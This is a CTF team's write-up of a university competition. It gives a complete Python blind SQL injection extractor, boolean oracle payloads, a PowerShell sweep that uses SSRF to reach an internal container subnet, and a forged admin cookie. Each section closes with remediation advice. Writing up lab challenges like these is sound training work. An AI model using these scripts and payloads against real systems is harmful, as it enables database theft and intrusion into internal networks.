# CTF TEKNOFEST 4.0 × AIRICE — Writeup & Recap

Post-event technical recap and writeups from **CTF TEKNOFEST 4.0 × AIRICE** (Air University Karachi Campus — December 15–17, 2026).

## Event Summary
- **Event:** CTF TEKNOFEST 4.0 × AIRICE
- **Dates:** December 15–17, 2026 (Air University Karachi Campus)
- **Result:** **13th Place** · **230 points**
- **Team:** `BLACKSTROKE` — Ali Mohammad Rajput *(Team Lead · 160 pts)* · Muhammad Subhan *(70 pts)*
- **Documented Solves:** `[25] Boolean Blind SQLi` *(Web · Hard · 30 pts)* + all 6 Forensics flags accepted via SSRF lateral pivot
- **Redaction Note:** Event LAN IP is replaced with `<TARGET_IP>`, and captured flags are kept as `FLAG{REDACTED}`

---

## `[25]` Boolean Blind SQLi

- **Event:** CTF TEKNOFEST 4.0 × AIRICE
- **Category:** Web *(Hard · 30 pts)*
- **Mode:** Team (`BLACKSTROKE`)
- **Target:** `http://<TARGET_IP>:10025` (*Apex Account Verification Gateway*)

### Summary
The `id` GET parameter was concatenated into an unquoted (numeric) SQL query, exposing a single true/false oracle per request. After fingerprinting the backend as **SQLite** (rather than MySQL/PostgreSQL), a Python binary-search extractor enumerated the schema and pulled the flag.

### Enumeration & Analysis
- **Injection point:** `GET /?id=<value>` in a numeric (unquoted) context.
- **Ruling out string context:** Quoted payloads (`'1 or 1`, `1' OR '1'='1`, `1' AND '1'='2`) all broke syntax and returned `Lookup Error: Invalid query syntax.`
- **Boolean oracle (unquoted):**
  - `1 OR 1=1` → `Record found: Account #... active in registry.` (**TRUE**)
  - `1 AND 1=2` → `Registry lookup: No account record matches ID.` (**FALSE**)
- **SQL dialect fingerprinting:** MySQL/PostgreSQL functions and metadata (`database()`, `information_schema`, `ASCII()`, `SUBSTRING()`) errored out. Switching to SQLite equivalents (`sqlite_master`, `pragma_table_info('<table>')`, `unicode()`, `substr()`) resolved the errors.
- *(Note: exact extracted table/column names and intermediate dump output were not preserved in session logs.)*

```text
# Manual oracle probes
1 OR 1=1
1 AND 1=2
```

### Solution Steps
1. Inspected the endpoint and found an *"Enter Employee ID"* verification form backed by `?id=`.
2. Tested quoted SQLi probes, confirmed syntax errors, and switched to unquoted boolean payloads (`1 OR 1=1` vs. `1 AND 1=2`) to establish the TRUE/FALSE oracle.
3. Built a Python `requests` binary-search extractor (initially assuming MySQL/PostgreSQL `LENGTH()`/`ASCII()`/`SUBSTRING()`).
4. Identified the backend as **SQLite** and updated metadata/string queries to `sqlite_master`, `pragma_table_info()`, `unicode()`, and `substr()`.
5. Fixed a subquery-aliasing syntax issue (SQLite rejects `AS alias(col)`) and added retry/backoff handling for transient errors (such as `database is locked`).
6. Ran the script to enumerate tables/columns and extract the flag character by character.

### Solver Script (`solve_sqli.py`)

```python
#!/usr/bin/env python3
"""
Boolean Blind SQLi solver - confirmed working against:
  GET http://<TARGET_IP>:10025/?id=<payload>
  TRUE  -> response contains "Record found"
  FALSE -> response contains "No account record matches ID"
No quotes needed - injection point is numeric context.
"""

import re
import time
import requests

BASE_URL = "http://<TARGET_IP>:10025/"
TRUE_INDICATOR = "Record found"
FALSE_INDICATOR = "No account record matches ID"
TIMEOUT = 5


def raw(payload: str) -> str:
    r = requests.get(BASE_URL, params={"id": payload}, timeout=TIMEOUT)
    time.sleep(0.05)
    return r.text


def oracle(condition_sql: str, retries: int = 5) -> bool:
    """True/False result of injecting: 1 AND (<condition_sql>). Retries on
    transient backend errors (e.g. SQLite 'database is locked' under load)."""
    last_snippet = None
    for attempt in range(retries):
        text = raw(f"1 AND ({condition_sql})")
        if TRUE_INDICATOR in text:
            return True
        if FALSE_INDICATOR in text:
            return False
        m = re.search(r"(Lookup Error.*?\.|Registry lookup.*?\.|Record found.*?\.)", text)
        last_snippet = m.group(1) if m else text[:300]
        time.sleep(0.3 * (attempt + 1))
    raise RuntimeError(f"Unexpected response for condition after {retries} retries: {condition_sql}\n--- message ---\n{last_snippet}")


def extract_length(subquery: str, max_len: int = 128) -> int:
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"LENGTH({subquery}) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo


def extract_string(subquery: str) -> str:
    length = extract_length(subquery)
    result = ""
    for pos in range(1, length + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if oracle(f"unicode(substr({subquery},{pos},1)) >= {mid}"):
                lo = mid
            else:
                hi = mid - 1
        result += chr(lo)
        print(f"  [{pos}/{length}] -> {result!r}")
    return result


def extract_row(subquery_select: str, offset: int) -> str:
    col_expr = subquery_select.split("SELECT", 1)[1].split("FROM", 1)[0].strip()
    col_name = col_expr.split()[-1].split(".")[-1]
    wrapped = f"(SELECT {col_name} FROM ({subquery_select} LIMIT 1 OFFSET {offset}) AS x)"
    return extract_string(wrapped)


def count_rows(subquery_select: str) -> int:
    lo, hi = 0, 200
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"(SELECT COUNT(*) FROM ({subquery_select}) AS x) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo


def sanity_check():
    assert oracle("1=1") is True
    assert oracle("1=2") is False
    print("[+] Oracle confirmed.\n")


def main():
    sanity_check()
    tables_query = "SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'"
    n_tables = count_rows(tables_query)
    print(f"[+] Number of tables: {n_tables}")

    table_names = []
    for i in range(n_tables):
        name = extract_row(tables_query, i)
        table_names.append(name)
        print(f"[+] Table: {name}")

    candidates = [t for t in table_names if any(k in t.lower() for k in ("flag", "secret", "token"))]
    if not candidates:
        candidates = table_names

    for table in candidates:
        cols_query = f"SELECT name FROM pragma_table_info('{table}')"
        n_cols = count_rows(cols_query)
        cols = [extract_row(cols_query, i) for i in range(n_cols)]
        print(f"[+] Table '{table}' columns: {cols}")

        flag_cols = [c for c in cols if any(k in c.lower() for k in ("flag", "secret", "token"))]
        if not flag_cols:
            flag_cols = cols
        for col in flag_cols:
            try:
                value = extract_string(f"(SELECT {col} FROM {table} LIMIT 1)")
                print(f"[+] {table}.{col} = {value}")
            except RuntimeError as e:
                print(f"[-] Could not extract {table}.{col}: {e}")


if __name__ == "__main__":
    main()
```

### Flag
`FLAG{REDACTED}`

### Key Takeaways & Remediation
- **Binary search cuts request count drastically:** Testing printable ASCII (`32–126`) via binary search takes at most ~7 requests per character instead of linear brute force.
- **Fingerprint SQL dialect early:** Most debugging time here came from dialect differences (`information_schema` / `ASCII()` / `SUBSTRING()` vs. `sqlite_master` / `pragma_table_info()` / `unicode()` / `substr()`), not the oracle itself.
- **Remediation:** Always use parameterized queries (prepared statements) and validate integer IDs server-side before querying the database.

---

## Unintended Lateral Pivot via SSRF (`[26]` SSRF Internal Fetch)

- **Origin Challenge:** `[26]` SSRF Internal Fetch — *Web / Hard (30 pts · 0 solves)*
- **Official Hint:** *"The URL fetcher can request loopback and internal addresses on behalf of the server."*
- **Impact:** Enumerated the shared internal Docker subnet (`172.19.0.0/24`) and retrieved 6 valid sibling-container flags (`chall_20`, `chall_09`, `chall_08`, `chall_28`, `chall_10`, `chall_19`)
- **Flag Status:** `FLAG{REDACTED}` *(accepted on scoreboard as Forensics flags; `[26]`'s own intended flag stayed unsolved)*

### Summary
While exploiting `[26]` (**Apex External Webhook Dispatcher**), the `url` GET parameter fetched arbitrary internal addresses without validation, reaching both `127.0.0.1` and the flat internal Docker bridge (`172.19.0.0/24`). Because challenges were hosted locally by IP without container isolation or authentication on `/`, sweeping port `80` across the subnet returned six sibling-container flags directly in HTTP response bodies.

### Enumeration & Analysis
1. Confirmed `<TARGET_IP>:10026/?url=` could fetch internal loopback and `172.19.0.0/24` addresses.
2. Swept ~30 hosts on `172.19.0.0/24` (port `80`) through the SSRF endpoint using PowerShell:

```powershell
$base = "http://<TARGET_IP>:10026/?url="
$target = [uri]::EscapeDataString("[http://172.19.0.6:80/](http://172.19.0.6:80/)")
Invoke-WebRequest -Uri ($base + $target) -UseBasicParsing
```

3. Discovered multiple internal challenge portals during the sweep (*Apex Enterprise SSO*, *Apex Staff Portal*, *Apex Corporate Knowledgebase*, *Apex Document Repository*, *Apex Network Diagnostic Gateway*, *Apex Account Verification Gateway*, *Apex Cloud Infrastructure - Diagnostic System*, *Apex Enterprise Vault - Authentication*, *Apex Microservice Identity Gateway*, and *Apex Public Asset Catalog*).

### Accepted Flags Captured via Pivot

| # | Container ID | Internal Address | Method | Status | Flag |
| :--- | :--- | :--- | :--- | :--- | :--- |
| 1 | `chall_20` | `172.19.0.6:80/` | SSRF GET via `[26]` | Accepted | `FLAG{REDACTED}` |
| 2 | `chall_09` | `172.19.0.13:80/` | SSRF GET via `[26]` | Accepted | `FLAG{REDACTED}` |
| 3 | `chall_08` | `172.19.0.17:80/` | SSRF GET via `[26]` | Accepted | `FLAG{REDACTED}` |
| 4 | `chall_28` | `172.19.0.18:80/` | SSRF GET via `[26]` | Accepted | `FLAG{REDACTED}` |
| 5 | `chall_10` | `172.19.0.19:80/` | SSRF GET via `[26]` | Accepted | `FLAG{REDACTED}` |
| 6 | `chall_19` | `172.19.0.31:80/` | SSRF GET via `[26]` | Accepted | `FLAG{REDACTED}` |

### Key Takeaways & Remediation
- **Isolate containers:** Sharing one flat Docker bridge network lets a single SSRF bug turn into lateral reconnaissance across sibling services.
- **Authenticate internal services:** Treating "not internet-facing" as a security control fails the moment any service in the same subnet allows arbitrary outbound fetches.
- **Lock down fetch endpoints:** Enforce strict scheme/host allowlists and block private/link-local IP ranges on URL-fetching features.

---

## Unsolved / Pending Upsolves

### `[03]` Cookie Role Flip *(Web · Easy · 10 pts · 4 solves)*
- **Target:** `http://<TARGET_IP>:10003`
- **Official Hint:** *"Inspect the `session_role` HTTP cookie; it contains Base64-encoded JSON role claims."*
- **Observation:** Cookie held unsigned Base64 JSON (`{"role": "guest", "user": "guest_user"}`). Forging `{"role": "admin", "user": "admin"}` was identified, but no captured flag was saved in session notes.

### `[26]` SSRF Internal Fetch — Intended Flag *(Web · Hard · 30 pts · 0 solves)*
- **Target:** `http://<TARGET_IP>:10026`
- **Status:** Confirmed internal SSRF and swept ~30 hosts on `172.19.0.0/24`, but the challenge's own flag was not located (finished the event with 0 solves).

### `[23]` Reverse Transformation *(Web/Crypto · Medium · 20 pts)*
- **Target:** `http://<TARGET_IP>:10023` (*Apex Firmware Checksum Validator*)
- **Hint captured:** `(c * 11 + 29) ^ 0x6C` (reversible affine transformation; submit via `POST /submit` with `flag=<FLAG_STRING>`)
- **Output captured:** `[115, 13, 132, 70, 10, 50, 249, 36, 173, 173, 94, 47, 34, 94, 111, 24, 67, 94, 117, 111, 36, 187, 98, 19, 142, 111, 160, 94, 36, 63, 65, 22, 3, 3, 34, 3, 16]`
- **Status:** Not attempted during the event — queued as a post-event Python upsolve.
